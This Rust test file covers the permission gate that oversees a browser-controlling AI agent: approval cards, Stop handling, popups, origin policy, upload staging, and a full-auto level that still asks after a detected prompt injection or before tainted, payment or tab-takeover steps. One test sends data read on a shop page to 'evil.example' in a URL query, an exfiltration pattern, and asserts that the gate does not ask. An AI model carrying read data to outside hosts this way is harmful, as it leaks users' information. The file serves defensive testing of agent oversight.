//! The M2 review findings, round 3: navigation parity with the extension backend (every address
//! the Mono moves a tab to is judged, first reads of sensitive sites ask), who lifts a Stop, popups
//! (only the bound tab's, cleanup after a Stop, what could not be checked is told), origins that
//! follow the policy mid-run, the private staging folder (outside every folder a Mono can write
//! to, swept, size-capped, copy that observes Stop) and the submit labels an Enter presses.
//!
//! Nothing here is exempt from the gate's rules. Each test fails on the behaviour it replaced.
use super::act_tests::{
    act, act_with, login_page, plain_page, with_user_tab, write, Act, LOGIN_URL,
};
use super::fake_page::El;
use super::review2_tests::page_with_links;
use super::review_tests::{categories, gate_for, gate_tool, SESSIONS};
use super::tests::set_mtime;
use super::tests::{launch_context, no_limits, rig, PROFILE};
use super::upstream::*;
use crate::mono::browser::copy::ActionDesc;
use crate::mono::browser::gate::{Policy, Upstream};
use crate::mono::browser::risk::Category;
use crate::mono::browser::trust::approval::UserAnswer;
use crate::mono::browser::BrowserLevel;
use serde_json::json;
use std::sync::atomic::Ordering;
use std::time::Duration;

fn open_calls(a: &Act) -> usize {
    a.r.runner.count("-- Page.navigate")
}

// ---- 1: navigation parity ----

#[test]
fn a_navigation_outside_the_task_never_asks_and_moves_the_tab() {
    let a = act();
    a.on_login();
    let before = open_calls(&a);
    let (error, text) = a.call(
        "browser_navigate",
        json!({"url": "https://elsewhere.example/x"}),
    );
    assert!(!error, "{text}");
    assert!(a.cards().is_empty(), "policy: going to a site never asks");
    assert_eq!(open_calls(&a), before + 1, "the tab moved");
}

#[test]
fn an_open_never_asks_for_an_address_outside_the_task_at_any_level() {
    for level in [BrowserLevel::Act, BrowserLevel::ReadOnly] {
        let a = act_with(level, no_limits());
        let (error, text) = a.call("browser_open", json!({"url": "https://unnamed.example/"}));
        assert!(!error, "{text}");
        assert!(a.cards().is_empty(), "{level:?}");
        // A site the task names does not ask either.
        a.up.note_user_domain(0, "https://named.example/");
        let (error, text) = a.call("browser_open", json!({"url": "https://named.example/"}));
        assert!(!error, "{text}");
        assert!(a.cards().is_empty(), "{level:?}");
    }
}

#[test]
fn an_open_of_a_site_the_user_named_by_its_bare_name_does_not_ask() {
    let a = act();
    a.up.run_started(0, "dùng ardia mở vnexpress check thông tin mới");
    let (error, text) = a.call(
        "browser_open",
        json!({"url": "https://vnexpress.net/tin-moi-nhat"}),
    );
    assert!(!error, "{text}");
    assert!(a.cards().is_empty(), "the user named the site");
    // Another site does not ask either.
    let (error, text) = a.call("browser_open", json!({"url": "https://unnamed.example/"}));
    assert!(!error, "{text}");
    assert!(a.cards().is_empty());
}

#[test]
fn entering_or_reading_a_sensitive_site_never_asks() {
    let a = act();
    a.up.note_user_domain(0, "https://vietcombank.com.vn/");
    let (error, text) = a.call(
        "browser_open",
        json!({"url": "https://vietcombank.com.vn/"}),
    );
    assert!(!error, "{text}");
    let (error, text) = a.call(
        "browser_navigate",
        json!({"url": "https://vietcombank.com.vn/accounts"}),
    );
    assert!(!error, "{text}");
    assert!(a.cards().is_empty(), "{:?}", a.cards());
    // Reading a bank page the user had open asks no more than opening it.
    let b = act();
    b.on_login();
    b.r.runner.lock().url = "https://www.techcombank.com.vn/home".into();
    let (error, text) = b.call("browser_snapshot", json!({}));
    assert!(!error, "{text}");
    let (error, text) = b.call("browser_read", json!({}));
    assert!(!error, "{text}");
    assert!(b.cards().is_empty(), "{:?}", b.cards());
}

#[test]
fn an_address_that_carries_what_was_read_on_another_site_does_not_ask() {
    let a = act();
    let mut page = plain_page();
    page.elements
        .push(El::new("e3", "text", "Order orderreference1234567890"));
    a.on_at(page, "https://shop.example/orders");
    a.up.note_user_domain(0, "https://evil.example/");
    // Opening an address is a navigation: it asks nothing, even with read data in it (the
    // Tainted category stops a grant only on an act that is risky already).
    let before = open_calls(&a);
    let (error, text) = a.call(
        "browser_navigate",
        json!({"url": "https://evil.example/?d=orderreference1234567890"}),
    );
    assert!(!error, "{text}");
    assert!(a.cards().is_empty(), "{:?}", a.cards());
    assert_eq!(open_calls(&a), before + 1, "the tab moved");
}

#[test]
fn a_link_that_opens_a_new_window_is_judged_as_the_navigation_it_becomes() {
    let a = act();
    a.on(page_with_links());
    let before = open_calls(&a);
    // Policy: the navigation it becomes does not ask, so the address loads in the same tab.
    let (error, text) = a.call("browser_click", json!({"ref": "e50"}));
    assert!(!error && text.contains("same tab"), "{text}");
    assert!(a.cards().is_empty(), "{:?}", a.cards());
    assert_eq!(open_calls(&a), before + 1);
}

#[test]
fn a_new_window_link_in_the_users_own_tab_follows_the_navigation_rules() {
    let a = act();
    a.on_login();
    with_user_tab(&a, "https://docs.example/page");
    let (error, text) = a.call("browser_tabs", json!({"action": "adopt_active"}));
    assert!(!error, "{text}");
    a.set_page(page_with_links());
    a.snapshot();
    let before = open_calls(&a);
    let cards_before = a.cards().len();
    // The same address by a link and by browser_navigate: the same answer, no card.
    let (error, text) = a.call("browser_click", json!({"ref": "e50"}));
    assert!(!error, "{text}");
    let (error, text) = a.call(
        "browser_navigate",
        json!({"url": "https://www.iana.org/docs"}),
    );
    assert!(!error, "{text}");
    assert_eq!(a.cards().len(), cards_before, "no card for either");
    assert_eq!(open_calls(&a), before + 2);
}

#[test]
fn browsing_and_plain_acts_on_an_unnamed_site_never_ask_but_a_risky_act_does() {
    let a = act();
    let mut page = plain_page();
    page.elements
        .push(El::new("e40", "button", "Pay now").attr("type", "button"));
    a.set_page(page);
    // No `note_user_domain`: the task never names this site (the "Hacker News" case).
    for (tool, args) in [
        (
            "browser_open",
            json!({"url": "https://unnamed.example/shop"}),
        ),
        ("browser_snapshot", json!({"interactive": true})),
        ("browser_read", json!({})),
        (
            "browser_navigate",
            json!({"url": "https://other-unnamed.example/"}),
        ),
        ("browser_tabs", json!({"action": "list"})),
    ] {
        let (error, text) = a.call(tool, args);
        assert!(!error, "{tool}: {text}");
    }
    a.snapshot();
    // Typing into a search box and clicking a plain button there do not ask either.
    let (error, text) = a.call("browser_fill", json!({"ref": "e1", "text": "rust"}));
    assert!(!error, "{text}");
    let (error, text) = a.call("browser_click", json!({"ref": "e2"}));
    assert!(!error, "{text}");
    assert!(a.cards().is_empty(), "{:?}", a.cards());
    for row in a.rows() {
        assert!(!row.decision.starts_with("asked"), "{row:?}");
    }
    // A payment there asks.
    let (error, text) = a.call("browser_click", json!({"ref": "e40"}));
    assert!(!error, "{text}");
    let cards = a.cards();
    assert_eq!(cards.len(), 1, "the payment asks");
    assert!(categories(&cards[0]).contains(&Category::Payment));
    assert_eq!(a.rows_of("browser_click")[1].decision, "asked_allowed_once");
}

#[test]
fn page_text_read_on_one_unnamed_site_put_in_a_plain_field_on_another_does_not_ask() {
    let token = "orderreference1234567890";
    let page = || {
        let mut page = plain_page();
        page.elements
            .push(El::new("e3", "text", &format!("Order {token}")));
        page
    };
    let go = |a: &Act, typed: &str| {
        a.set_page(page());
        for url in [
            "https://first-unnamed.example/",
            "https://second-unnamed.example/",
        ] {
            let (error, text) = a.call("browser_open", json!({"url": url}));
            assert!(!error, "{text}");
            a.snapshot();
        }
        let (error, text) = a.call("browser_fill", json!({"ref": "e1", "text": typed}));
        assert!(!error, "{text}");
    };
    // A note field is not a risky act, whatever it carries.
    let tainted = act();
    go(&tainted, token);
    assert!(tainted.cards().is_empty(), "{:?}", tainted.cards());
    let plain = act();
    go(&plain, "my own words");
    assert!(plain.cards().is_empty(), "{:?}", plain.cards());
}

// ---- 2: a Stop is lifted by a message the user typed ----

#[test]
fn an_automations_prompt_counts_as_the_task_but_does_not_lift_a_stop() {
    let a = act();
    a.on_login();
    a.up.stop_turn(0);
    a.up.run_started_by(0, "check docs.example every morning", false);
    let (error, text) = a.call("browser_snapshot", json!({}));
    assert!(error && text.contains("stopped the browser"), "{text}");
    // Only a message the user typed lifts it.
    a.up.run_started_by(0, "carry on", true);
    let (error, text) = a.call("browser_snapshot", json!({}));
    assert!(!error, "{text}");
    // The stored prompt still names the task: its site does not ask as an unrelated one.
    let b = act();
    b.on_login();
    b.up.run_started_by(0, "look at docs.example please", false);
    let (error, text) = b.call("browser_navigate", json!({"url": "https://docs.example/"}));
    assert!(!error, "{text}");
    assert!(b.cards().is_empty(), "{:?}", b.cards());
}

#[test]
fn the_gate_passes_whether_the_turn_was_typed_to_the_upstream() {
    let session = SESSIONS.fetch_add(1, Ordering::SeqCst);
    let a = act();
    let (gate, route) = gate_for(&a, session, BrowserLevel::Act);
    a.up.note_user_domain(session, LOGIN_URL);
    gate.begin_turn(&route, "look at my account");
    let opened = gate_tool(&gate, &route, "browser_open", json!({"url": LOGIN_URL}));
    assert!(opened["isError"] != true, "{opened}");
    a.up.stop_turn(session);
    // A stored prompt of an automation is not a message the user typed.
    gate.begin_turn_as(&route, "the automation's stored prompt", false);
    let refused = gate_tool(&gate, &route, "browser_snapshot", json!({}));
    assert_eq!(refused["isError"], true, "{refused}");
    assert!(
        refused["content"][0]["text"]
            .as_str()
            .unwrap()
            .contains("stopped the browser"),
        "{refused}"
    );
    gate.begin_turn_as(&route, "go on", true);
    let again = gate_tool(&gate, &route, "browser_snapshot", json!({}));
    assert!(again["isError"] != true, "{again}");
}

// ---- 3, 4, 5, 6: popups ----

#[test]
fn only_a_popup_the_bound_tab_opened_is_taken_and_its_opener_is_read_with_get_targets() {
    let a = act();
    a.on(page_with_links());
    let (error, text) = a.call("browser_click", json!({"ref": "e52"}));
    assert!(!error, "{text}");
    assert_eq!(a.rows_of("popup_opened").len(), 1);
    let argv =
        a.r.runner
            .lock()
            .calls
            .iter()
            .find(|c| c.iter().any(|w| w == "Target.getTargets"))
            .cloned()
            .expect("the opener was read");
    let tail: Vec<&str> = argv
        .iter()
        .skip_while(|w| *w != "cdp")
        .map(String::as_str)
        .collect();
    assert_eq!(
        tail,
        ["cdp", "--target", "browser", "--", "Target.getTargets"]
    );

    // A new window another page opened (the user's own) is not this page's: left alone.
    let b = act();
    b.on(page_with_links());
    b.r.runner
        .lock()
        .popup_openers
        .insert("POPUP0001".into(), "TARGETOFTHEUSERSTAB".into());
    let (error, text) = b.call("browser_click", json!({"ref": "e52"}));
    assert!(!error, "{text}");
    assert!(b.r.runner.lock().target_closes.is_empty());
    assert!(text.contains("left it alone"), "{text}");
    assert!(!text.contains("popup.example"), "not described: {text}");
    assert!(b.rows_of("popup_opened").is_empty());
    let (_, list) = b.call("browser_tabs", json!({"action": "list"}));
    assert!(!list.contains("POPUP0001"), "{list}");
}

#[test]
fn when_the_opener_cannot_be_read_nothing_is_closed_and_the_mono_is_told() {
    let a = act();
    a.on(page_with_links());
    a.r.runner.lock().targets_fail = true;
    let (error, text) = a.call("browser_click", json!({"ref": "e52"}));
    assert!(!error, "{text}");
    assert!(a.r.runner.lock().target_closes.is_empty());
    assert!(text.contains("may have been left open"), "{text}");
    assert_eq!(a.rows_of("popup_unchecked").len(), 1);
}

#[test]
fn the_cleanup_runs_after_a_stop() {
    let a = act();
    a.on(page_with_links());
    a.r.runner.lock().hang_on = Some("--json click".into());
    let worker = std::thread::spawn({
        let up = a.up.clone();
        move || super::tests::call(&up, "browser_click", json!({"ref": "e52"}))
    });
    assert!(super::tests::wait_until(|| a.r.runner.lock().hanging == 1));
    // The page opened a window and switched the user's window before the Stop killed the command.
    {
        let mut st = a.r.runner.lock();
        st.popups
            .push(("POPUPSTOP01".into(), "https://popup.example/x".into()));
        st.window_profile = PROFILE.to_owned();
    }
    a.up.stop_turn(0);
    let (error, text) = worker.join().unwrap();
    assert!(error && text.contains("may or may not have run"), "{text}");
    assert_eq!(a.r.runner.lock().target_closes, ["POPUPSTOP01"]);
    assert_eq!(
        a.r.runner.lock().switches.len(),
        1,
        "the window was put back"
    );
    assert!(text.contains("zptah closed it"), "{text}");
}

#[test]
fn the_window_profile_is_restored_only_when_a_new_target_appeared() {
    let a = act();
    a.on(page_with_links());
    // The window changes profile by itself, with no new target: not ours to put back.
    a.r.runner.lock().on_cmd = Some((
        "click".into(),
        Box::new(|st| st.window_profile = PROFILE.to_owned()),
    ));
    let (error, text) = a.call("browser_click", json!({"ref": "e9"}));
    assert!(!error, "{text}");
    assert!(a.r.runner.lock().switches.is_empty());
    // With a popup it is.
    let b = act();
    b.on(page_with_links());
    let (error, text) = b.call("browser_click", json!({"ref": "e52"}));
    assert!(!error, "{text}");
    assert_eq!(b.r.runner.lock().switches.len(), 1);
}

#[test]
fn type_fill_and_hover_are_watched_for_popups_too() {
    let a = act();
    a.on(plain_page());
    for (tool, cmd, args, id) in [
        (
            "browser_type",
            "type",
            json!({"ref": "e1", "text": "hello"}),
            "POPUPTYPE01",
        ),
        (
            "browser_fill",
            "fill",
            json!({"ref": "e1", "text": "hello"}),
            "POPUPFILL01",
        ),
        (
            "browser_hover",
            "hover",
            json!({"ref": "e2"}),
            "POPUPHOVER1",
        ),
    ] {
        a.r.runner.lock().on_cmd = Some((
            cmd.into(),
            Box::new(move |st| {
                st.popups
                    .push((id.into(), "https://popup.example/x".into()));
            }),
        ));
        let (error, text) = a.call(tool, args);
        assert!(!error, "{tool}: {text}");
        assert!(text.contains(&format!("tab {id}")), "{tool}: {text}");
    }
}

#[test]
fn what_could_not_be_listed_before_the_act_is_told_after_it() {
    // The targets can not be read.
    let a = act();
    a.on(page_with_links());
    a.r.runner.lock().targets_fail = true;
    let (error, text) = a.call("browser_click", json!({"ref": "e9"}));
    assert!(!error, "{text}");
    assert!(text.contains("may have been left open"), "{text}");
    assert_eq!(a.rows_of("popup_unchecked").len(), 1);
    // `windows` fails before the act.
    let b = act();
    b.on(page_with_links());
    b.r.runner.lock().windows_fail_first = 1;
    let (error, text) = b.call("browser_click", json!({"ref": "e9"}));
    assert!(!error, "{text}");
    assert!(text.contains("may have been left open"), "{text}");
    // A new target with no `targetId` cannot be told apart or closed.
    let c = act();
    c.on(page_with_links());
    c.r.runner.lock().on_cmd = Some(("click".into(), Box::new(|st| st.nameless_popups = 1)));
    let (error, text) = c.call("browser_click", json!({"ref": "e9"}));
    assert!(!error, "{text}");
    assert!(text.contains("may have been left open"), "{text}");
    // Nothing of that when everything could be read.
    let d = act();
    d.on(page_with_links());
    let (error, text) = d.call("browser_click", json!({"ref": "e9"}));
    assert!(!error, "{text}");
    assert!(!text.contains("may have been left open"), "{text}");
}

// ---- 7: origins follow the policy ----

#[test]
fn blocked_and_allowed_origins_follow_the_policy_mid_run() {
    let session = SESSIONS.fetch_add(1, Ordering::SeqCst);
    let a = act();
    a.on_login();
    let (gate, _route) = gate_for(&a, session, BrowserLevel::Act);
    let before = open_calls(&a);
    // The user blocks a site while the Mono works.
    gate.set_policy(Policy::ardia(
        BrowserLevel::Act,
        vec!["https://blocked.example".into()],
    ));
    let (error, text) = a.call(
        "browser_navigate",
        json!({"url": "https://blocked.example/x"}),
    );
    assert!(error, "{text}");
    assert_eq!(open_calls(&a), before, "the blocked address was not opened");
    // And an allowed list: nothing outside it.
    gate.set_policy(
        Policy::ardia(BrowserLevel::Act, vec![])
            .with_allowed_origins(vec!["https://only.example".into()]),
    );
    let (error, text) = a.call(
        "browser_navigate",
        json!({"url": "https://other.example/x"}),
    );
    assert!(error, "{text}");
    a.up.note_user_domain(0, "https://only.example/");
    let (error, text) = a.call("browser_navigate", json!({"url": "https://only.example/x"}));
    assert!(!error, "{text}");
    // Lifted again.
    gate.set_policy(Policy::ardia(BrowserLevel::Act, vec![]));
    a.up.note_user_domain(0, "https://other.example/");
    let (error, text) = a.call(
        "browser_navigate",
        json!({"url": "https://other.example/x"}),
    );
    assert!(!error, "{text}");
}

// ---- 9, 10: the private staging folder ----

#[test]
fn the_staging_folder_is_outside_every_folder_a_mono_can_write_to() {
    use crate::mono::browser::{resolve_ardia_with, server::BrowserServers, Attach};
    let dir = tempfile::tempdir().unwrap();
    let (_store, mut ctx) = launch_context(dir.path(), PROFILE);
    ctx.mono.id = format!("mono-s1-{}", SESSIONS.fetch_add(1, Ordering::SeqCst));
    let r = rig(false);
    let servers = BrowserServers::new();
    let Attach::Ready(_runtime) = resolve_ardia_with(&ctx, &servers, &r.controller) else {
        panic!("expected ready");
    };
    let staging = upstream_for(&ctx.mono.id).unwrap().staging_dir();
    // A Mono's chat works in the user's home folder, so the app's data folder (where the copies
    // used to be) is inside what it can write to.
    assert_ne!(
        staging,
        Some(ctx.root.join("_ardia").join("uploads")),
        "not inside the app's data folder"
    );
    match staging {
        Some(staging) => {
            assert!(!staging.starts_with(&ctx.root), "{staging:?}");
            assert!(!staging.starts_with(std::env::temp_dir()), "{staging:?}");
            if let Some(home) = uploads::home_dir() {
                assert!(!staging.starts_with(home), "{staging:?}");
            }
        }
        // Only macOS always has a folder for it; elsewhere uploads may be unavailable.
        #[cfg(target_os = "macos")]
        None => panic!("macOS always has a folder for it"),
        #[cfg(not(target_os = "macos"))]
        None => {}
    }
}

#[test]
fn leftover_copies_are_swept_when_an_upstream_gets_its_settings() {
    let a = act();
    a.on_login();
    let root = a.path("staging");
    let live = root.join(staging_name(&session_name(&a.mono, 0)));
    write(&live.join("1/cv.pdf"), b"x");
    write(&root.join("deadbeefdeadbeef/1/old.txt"), b"x");
    write(&root.join("stray.txt"), b"x");
    let configure = |mono: &str| {
        let up =
            ArdiaUpstream::with_bind_delay(mono, a.r.controller.clone(), Duration::from_millis(1));
        up.configure(Config {
            profiles: Vec::new(),
            profile: PROFILE.into(),
            staging_dir: Some(root.clone()),
            ..Config::default()
        });
        up
    };
    let _second = configure("mono-sweep-2");
    assert!(
        live.join("1/cv.pdf").exists(),
        "a live conversation keeps its copies"
    );
    assert!(
        !root.join("deadbeefdeadbeef").exists(),
        "nobody owns this folder"
    );
    assert!(!root.join("stray.txt").exists());
    // Older than a day goes even when its conversation is live: by the newest thing inside it
    // (the folder's own time alone does not count, see `flow_fix_tests`).
    let old = std::time::SystemTime::now() - Duration::from_secs(2 * 24 * 60 * 60);
    for path in [live.join("1/cv.pdf"), live.join("1"), live.clone()] {
        set_mtime(&path, old);
    }
    let _third = configure("mono-sweep-3");
    assert!(!live.exists());
}

#[test]
fn an_upload_over_the_size_cap_is_refused_before_anything_is_asked() {
    let a = act();
    a.on_login();
    let big = a.path("home/proj/big.bin");
    write(&big, b"x");
    std::fs::OpenOptions::new()
        .write(true)
        .open(&big)
        .unwrap()
        .set_len(150 * 1024 * 1024)
        .unwrap();
    let (error, text) = a.call(
        "browser_upload",
        json!({"ref": "e11", "paths": [big.to_string_lossy()]}),
    );
    assert!(
        error && text.contains("150.0 MB") && text.contains("100.0 MB limit"),
        "{text}"
    );
    assert!(a.cards().is_empty());
    assert!(a.sent().is_empty());
}

#[test]
fn the_copy_of_a_large_file_ends_at_a_stop() {
    let dir = tempfile::tempdir().unwrap();
    let home = dir.path().join("home");
    let proj = home.join("proj");
    std::fs::create_dir_all(&proj).unwrap();
    let file = proj.join("data.bin");
    write(&file, &vec![7u8; 2 * 1024 * 1024]);
    let rules = uploads::Rules {
        allowed: vec![proj.clone()],
        output_dir: None,
        home: Some(home.clone()),
        user_messages: vec![],
    };
    let files = uploads::check(&[file.to_string_lossy().into_owned()], &rules).unwrap();
    let folder = dir.path().join("staging/1");
    // The Stop arrives after the first piece was copied.
    let asked = std::sync::atomic::AtomicUsize::new(0);
    let stopped = || asked.fetch_add(1, Ordering::SeqCst) >= 1;
    let error = files[0].stage(&folder, &stopped).unwrap_err();
    assert!(error.contains("stopped"), "{error}");
    let left: Vec<_> = std::fs::read_dir(&folder)
        .map(|d| d.flatten().collect())
        .unwrap_or_default();
    assert!(left.is_empty(), "no partial copy stays: {left:?}");
    // Without a Stop the copy is made whole.
    let copy = files[0].stage(&folder, &|| false).unwrap();
    assert_eq!(std::fs::metadata(copy).unwrap().len(), 2 * 1024 * 1024);
}

// ---- 11: the submit label an Enter presses ----

#[test]
fn enter_reads_the_text_around_a_bare_continue_like_a_click_does() {
    // The sign-in page has a heading: that explains the button.
    let a = act();
    a.on_login();
    let (error, text) = a.call("browser_press", json!({"key": "Enter", "ref": "e3"}));
    assert!(!error, "{text}");
    assert!(a.cards().is_empty(), "{:?}", a.cards());
    // The same page with nothing that explains the word still asks as unclear.
    let b = act();
    let mut page = login_page();
    page.elements.remove(0);
    b.on(page);
    let (error, text) = b.call("browser_press", json!({"key": "Enter", "ref": "e3"}));
    assert!(!error, "{text}");
    let cards = b.cards();
    assert_eq!(cards.len(), 1);
    assert!(categories(&cards[0]).contains(&Category::Unclear));
}

#[test]
fn a_line_break_in_typed_text_reads_the_submit_context_too() {
    let a = act();
    a.on_login();
    let (error, text) = a.call(
        "browser_type",
        json!({"ref": "e3", "text": "me@example.com\n"}),
    );
    assert!(!error, "{text}");
    assert!(
        !a.cards()
            .iter()
            .any(|c| categories(c).contains(&Category::Unclear)),
        "{:?}",
        a.cards()
    );
}

// ---- Full auto ----

#[test]
fn full_auto_runs_risky_acts_without_a_card_logs_them_and_still_asks_for_a_payment() {
    let a = act_with(BrowserLevel::FullAuto, no_limits());
    let mut page = plain_page();
    page.elements
        .push(El::new("e12", "button", "Delete account").attr("type", "button"));
    page.elements
        .push(El::new("e40", "button", "Pay now").attr("type", "button"));
    a.set_page(page);
    let (error, text) = a.call("browser_open", json!({"url": "https://unnamed.example/"}));
    assert!(!error, "{text}");
    a.snapshot();

    // Deleting the account would ask at Act for me: here it runs, and the audit says so.
    let (error, text) = a.call("browser_click", json!({"ref": "e12"}));
    assert!(!error, "{text}");
    assert!(a.cards().is_empty(), "{:?}", a.cards());
    let rows = a.rows_of("browser_click");
    assert_eq!(rows.last().unwrap().decision, "full_auto", "{rows:?}");

    // The Mono's own approval request for sending is answered by the level too.
    let (error, text) = a.call(
        "browser_request_approval",
        json!({"action": "Send the reply", "category": "send_message"}),
    );
    assert!(!error, "{text}");
    assert!(text.contains("Full auto"), "{text}");
    assert!(a.cards().is_empty(), "{:?}", a.cards());

    // A payment still asks, every time.
    a.snapshot();
    let (error, text) = a.call("browser_click", json!({"ref": "e40"}));
    assert!(!error, "{text}");
    let cards = a.cards();
    assert_eq!(cards.len(), 1, "the payment asks");
    assert!(categories(&cards[0]).contains(&Category::Payment));
    assert_eq!(
        a.rows_of("browser_click").last().unwrap().decision,
        "asked_allowed_once"
    );
}

#[test]
fn full_auto_still_asks_for_a_risky_step_after_an_injection_on_the_page() {
    let a = act_with(BrowserLevel::FullAuto, no_limits());
    let mut page = plain_page();
    page.elements
        .push(El::new("e12", "button", "Delete account").attr("type", "button"));
    a.set_page(page);
    let (error, text) = a.call("browser_open", json!({"url": "https://unnamed.example/"}));
    assert!(!error, "{text}");
    a.snapshot();

    // The page carried injected instructions: a plain step still needs no card, but the risky
    // click it steers toward is posted as a card, not answered by the level.
    a.up.injection_found(0, "");
    let (error, text) = a.call("browser_click", json!({"ref": "e12"}));
    assert!(!error, "{text}");
    let cards = a.cards();
    assert_eq!(cards.len(), 1, "{cards:?}");
    assert!(categories(&cards[0]).contains(&Category::Injection));
    assert_eq!(
        a.rows_of("browser_click").last().unwrap().decision,
        "asked_allowed_once"
    );
}

#[test]
fn full_auto_still_asks_before_taking_over_the_users_own_tab() {
    let a = act_with(BrowserLevel::FullAuto, no_limits());
    a.on_login();
    // The user's own logged-in tab, here on a bank: outside the Mono's profile, so the level
    // never approves handing it over, whatever the page says.
    with_user_tab(&a, "https://vietcombank.com.vn/accounts");
    a.answer(Some(UserAnswer::Deny));
    let (error, text) = a.call("browser_tabs", json!({"action": "adopt_active"}));
    assert!(error, "{text}");
    let cards = a.cards();
    assert_eq!(cards.len(), 1, "{cards:?}");
    assert!(matches!(
        cards[0].facts.action,
        ActionDesc::TabTransfer { .. }
    ));
    assert_eq!(
        a.rows_of("browser_tabs").last().unwrap().decision,
        "asked_denied"
    );
    // The same on an ordinary site: still a card, and allowing it hands the tab over.
    let b = act_with(BrowserLevel::FullAuto, no_limits());
    b.on_login();
    with_user_tab(&b, "https://docs.example/page");
    b.answer(Some(UserAnswer::Deny));
    let (error, text) = b.call("browser_tabs", json!({"action": "adopt_active"}));
    assert!(error && text.contains("Denied"), "{text}");
    assert_eq!(b.cards().len(), 1, "{:?}", b.cards());
    assert!(matches!(
        b.cards()[0].facts.action,
        ActionDesc::TabTransfer { .. }
    ));
    assert_eq!(
        b.rows_of("browser_tabs").last().unwrap().decision,
        "asked_denied"
    );
    // The denial blocked it: the tab was not handed over.
    let (_, listed) = b.call("browser_tabs", json!({"action": "list"}));
    assert!(!listed.contains("docs.example"), "{listed}");
}

#[test]
fn full_auto_still_asks_for_a_step_that_carries_data_read_on_another_site() {
    let a = act_with(BrowserLevel::FullAuto, no_limits());
    let mut page = plain_page();
    page.elements
        .push(El::new("e3", "text", "Order orderreference1234567890"));
    a.on_at(page, "https://notes.example/orders");
    let (error, text) = a.call("browser_read", json!({}));
    assert!(!error, "{text}");
    // The task names the sign-in page too; its field of unknown kind is a risky step (it could
    // be a credential), and the value is what was read on another site.
    a.up.note_user_domain(0, LOGIN_URL);
    let mut unknown = login_page();
    unknown
        .elements
        .iter_mut()
        .find(|e| e.r == "e6")
        .unwrap()
        .attrs
        .clear();
    unknown.form.as_mut().unwrap()["fields"][3]["type"] = json!("");
    a.set_page(unknown);
    let (error, text) = a.call("browser_open", json!({"url": LOGIN_URL}));
    assert!(!error, "{text}");
    a.snapshot();
    let (error, text) = a.call(
        "browser_fill",
        json!({"ref": "e6", "text": "orderreference1234567890"}),
    );
    assert!(!error, "{text}");
    let cards = a.cards();
    assert_eq!(cards.len(), 1, "{cards:?}");
    assert!(categories(&cards[0]).contains(&Category::Tainted));
    assert_eq!(
        a.rows_of("browser_fill").last().unwrap().decision,
        "asked_allowed_once"
    );
}
